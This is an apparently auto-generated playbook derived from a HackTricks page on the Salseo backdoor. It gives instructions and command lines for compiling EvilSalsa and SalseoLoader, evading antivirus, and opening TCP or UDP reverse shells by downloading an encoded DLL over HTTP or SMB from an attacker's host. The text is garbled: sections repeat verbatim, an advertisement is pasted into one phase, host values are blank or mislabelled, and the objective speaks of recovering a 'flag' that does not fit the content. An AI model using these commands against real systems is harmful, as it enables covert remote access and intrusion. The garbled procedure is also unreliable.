# Salseo

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C5AB1EABCD844815`
> Repository: shishirsub10/hacktricks
> Original path: backdoors/salseo.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/backdoors/salseo.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Download the source code from the github and compile EvilSalsa and SalseoLoader. You will need Visual Studio installed to compile the code. Compile those projects for the architecture of the windows box where your are going to use them(If the Windows supports x64 compile them for that architectures). You can select the architecture inside Visual Studio in the left "Build" Tab in "Platform Target". (\*\*If you can't find this options press in "Project Tab" and then in "\ Properties") Then, build both projects (Build -> Build Solution) (Inside the logs will appear the path of the executable):

## Concept

Download the source code from the github and compile EvilSalsa and SalseoLoader. You will need Visual Studio installed to compile the code. Compile those projects for the architecture of the windows box where your are going to use them(If the Windows supports x64 compile them for that architectures). You can select the architecture inside Visual Studio in the left "Build" Tab in "Platform Target". (\*\*If you can't find this options press in "Project Tab" and then in "\ Properties") Then, build both projects (Build -> Build Solution) (Inside the logs will appear the path of the executable):

## Objective

Reproduce the documented solution for Salseo and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Windows
- Getting a TCP reverse shell (downloading encoded dll through HTTP)
- Getting a UDP reverse shell (downloading encoded dll through SMB)
- Test the generated Dll

## Tools

netcat, python, file, impacket

## Phases

### analysis: Windows

Ok, now you have everything you need to execute all the Salseo thing: the encoded EvilDalsa.dll and the binary of SalseoLoader. Upload the SalseoLoader.exe binary to the machine. They shouldn't be detected by any AV...

Documented artifact:
EncrypterAssembly.exe   
EncrypterAssembly.exe EvilSalsax.dll password evilsalsa.dll.txt

### exploitation: **Getting a TCP reverse shell (downloading encoded dll through HTTP)**

Remember to start a nc as the reverse shell listener and a HTTP server to serve the encoded evilsalsa.

Documented artifact:
SalseoLoader.exe password http:///evilsalsa.dll.txt reversetcp

### exploitation: **Getting a UDP reverse shell (downloading encoded dll through SMB)**

Remember to start a nc as the reverse shell listener, and a SMB server to serve the encoded evilsalsa (impacket-smbserver).

Documented artifact:
SalseoLoader.exe password \\/folder/evilsalsa.dll.txt reverseudp

### analysis: Test the generated Dll

Copy and paste the Dll where you want to test it. Execute: If no error appears, probably you have a functional DLL!!

**Expected:** rundll32.exe SalseoLoader.dll,main

### analysis: CMD

Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the telegram group or follow us on Twitter 🐦 @hacktricks\_live. Share your hacking tricks by submitting PRs to the HackTricks and HackTric

Documented artifact:
set pass=password
set payload=http://{target_ip}/evilsalsax64.dll.txt
set lhost={target_ip}
set lport=1337
set shell=reversetcp
rundll32.exe SalseoLoader.dll,main

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `backdoors/salseo.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/backdoors/salseo.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
